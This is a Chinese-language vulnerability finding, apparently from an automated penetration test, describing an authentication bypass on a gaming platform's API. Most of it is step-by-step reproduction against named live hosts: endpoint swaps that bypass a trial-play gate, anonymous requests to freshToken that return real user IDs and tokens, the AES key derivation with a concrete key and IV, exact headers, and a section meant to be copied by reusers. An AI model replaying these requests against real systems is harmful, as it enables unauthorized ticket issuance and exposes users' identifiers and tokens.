## 漏洞定性
同一组参数 POST /hall/api/gameCenter/gameApi/login 被「此三方不支持游戏试玩」策略门拒绝（errorCode:41023004），只换端点打同族 localLogin 即 200 并签发真实第三方游戏启动票据（launcher HTML 内嵌 base64 gob 携带真实 auth_key / ot UUID）。另 /hall/api/gameCenter/fb/freshToken 在 chipher 语态下，零 token 与 guest 静态 token 两态逐字节同构返回 code:1，向匿名请求者下发真实平台主体 userIdx 与可用会员 token(tt_…)，票据签发面凭据校验 fail-open。

## 前置条件
- 无需账号：token 头取站点匿名下发的公开游客静态 token（GET /hall/api/gohal/getSysInfo?siteCode=<n>&currency=CNY&language=zh&platformType=web → data.token）。
- localLogin 必须明文语态：x-data-mode: plain + content-type: application/json（该 handler crypto:{enable:false}，用 chipher 密文体打会落 41020）。
- 直连网关须 --noproxy（默认 CONNECT 代理会出空包）。
- 最小头族：sitecode / currency:CNY / language:zh / platformtype:5 / device / domain。

## 复现
A) 试玩策略门对照
POST /hall/api/gameCenter/gameApi/login
  x-data-mode: plain, content-type: application/json
  sitecode: <n>
  {"os_type":3,"gameid":2000065,"platfromid":200}
→ 200/131B {"errorCode":41023004,"code":3004,"msg":"此三方不支持游戏试玩哦！..."}

B) 只换端点绕过
POST /hall/api/gameCenter/gameApi/localLogin
  （同一组头与 body）
→ 200/70566B {"code":1,"msg":"返回成功","data":{"platfromid":200,"gameid":2000065,...,"url":[{"url":"<!DOCTYPE html>...game-launcher BY PG SOFT..."}]}}
  解析 data.url[0].url 内嵌 base64 gob → ot=<UUID> / auth_key=<...> / 静态域与备用 api 域列表

C) 票据签发面 fail-open（chipher）
POST /hall/api/gameCenter/fb/freshToken
  x-data-mode: chipher, content-type: text/plain, sitecode/<站点头>
  body = AES-128-CBC(md5(token+md5(token))[2:18], IV=5421698523412578)("{}")
→ 200/512B 解密 {"code":1,"data":{"userIdx":<真实主体>,"balance":2000,"token":"tt_<REDACTED>","apiServerAddress":"https://a.x8a4.com","domains":[...]}}
  带 guest 静态 token 与完全不带 token 两态返回体逐字节同构、tt_ token 一致 → 签发不依赖任何有效凭据。

## 基线对照（排除统一拦截层/框架兜底）
- /hall/api/gameCenter/gold → 200/216B code:1（同会话可读）
- 不存在路径 /gameCenter/gameApi/zzloginprobe9 → 404/9B 且无 x-env 头
→ 41023004/41020 是 handler 内业务分支，非框架 404、非 WAF 伪造 200。

## 跨站复现与阴性对照（siteCode 1932，task#161 finding#581，2026-11-09）
- 目标：https://ayassesbd.dbsessay.com（主站 no1-487.apetcute.com 的 api_domain；直连 requests trust_env=False）
- 前置（全匿名可得）：GET /hall/api/gohal/getSysInfo?siteCode=1932&currency=CNY&language=zh&platformType=web → data.token=b2e3d672-9d88-47a7-81b4-9d7ffc62054f；K1=md5(token+md5(token))[2:18]=46233ef7d5e864a0，IV=5421698523412578，AES-128-CBC/ZeroPadding。
- 零凭据签发：POST /hall/api/gameCenter/fb/freshToken（头 siteCode:1932 / currency:CNY / language:zh-CN / platformType:5 / device:6f1a2b3c-4d5e-6f70-8192-a3b4c5d6e7f8 / x-data-mode:chipher / content-type:text/plain，**请求头完全不含 token**，body=enc("{}")）→ 200/512B，X-Env-Go-Biz-Game-Center-V2:0 + X-Env-Go-Biz-Member-Center-V2:0，解密 {"code":1,"msg":"返回成功","data":{"userIdx":931173327,"balance":2000,"token":"tt_<REDACTED>","apiServerAddress":"https://a.x8qz.com","merchantUserId":"","operatorId":"","extend":"{\"bettingMethod\":0,\"followBettingReminder\":0,\"market\":1}","domains":["https://a.x8a4.com","https://174.35.83.4:30989"]}}
- 业务字段无关性：chipher 空体与 {os_type:3} 两档返回体除 time 外同构 → 签发不依赖任何业务字段。
- 阴性对照四档（字节级分离，档位谱 9B/94B/512B，排除统一拦截层伪造 200）：
  · 随机 action /hall/api/gameCenter/qaRndAct9x2z9z（chipher 同头）→ 404/9B "Not Found"，无任何 x-env-* 头
  · 畸形密文 "not-a-valid-ciphertext!!" 打同一真实 action → 200/94B {"errorCode":41020,...}
  · plain 语态空体打 freshToken → 200/94B 41020（证实该 handler 强制 chipher）
  · chipher 空体 → 200/512B code:1 → chipher 解析后业务层被真实调起
- 影响边界证否：tt_ token 回打本平台 /hall/api/gameCenter/gold 与 /hall/api/member/user/info 均落 410099「The current device has been logged out」网关设备门 → 该 token 不绑定本平台会话上下文，消费域为第三方 apiServerAddress（按不出站约束未直连验证）；同命名空间 gold 零凭据仍返回 game_gold=2000。定性为认证层缺失 + 非预期票据/主体标识下发，不按平台会话接管上报。

## 判据（复用者照抄）
- 随机 action → 404/9B 无 x-env 头；真实 action 畸形密文/plain → 200/94B 41020；chipher 空体 → 200/512B code:1：四档齐 → 强制 chipher 且签发 fail-open 成立，512B 非 WAF/框架兜底。
- tt_ 回打本平台落 410099 设备门 → 只报票据签发面，不报平台会话接管。

## DTO 来源
前端 chunk 中 login/localLogin/logout 均 crypto:{enable:!1}（明文）；DTO 由 OH(e)={os_type:...,...e} 构造（snake_case：os_type/gameid/platfromid/user_type）。枚举 os_type {IOS:1,Android:2,PC:3}、user_type {Formal:0,Demo:1}。种子 gameid/platformId 取自站点 lobby 配置。

## 失败常见原因
- 41020「游戏平台已关闭」/fb login：语态错（用了 chipher 打明文 handler 或反之）。
- 41022006「参数异常」：body 字段名/结构错（需 snake_case；platfromid 拼写如此）。
- 假 404：路径拼错或没带最小头族。
- 主站前端域名打 /hall/api/* → SPA 404/310B 假阴性，须打 api_domain（同后端网关）。

## 影响边界
成立部分：网关侧票据签发面在无凭据时 fail-open，并把真实平台主体标识与可用会话 token 无差别下发。票据消费面（apiServerAddress/domains）为第三方体育平台域，按操作约束未直连验证，故未证明可在第三方侧真实下令/下注；tt_ token 回打本平台落 410099 设备门，未签发平台自身会话。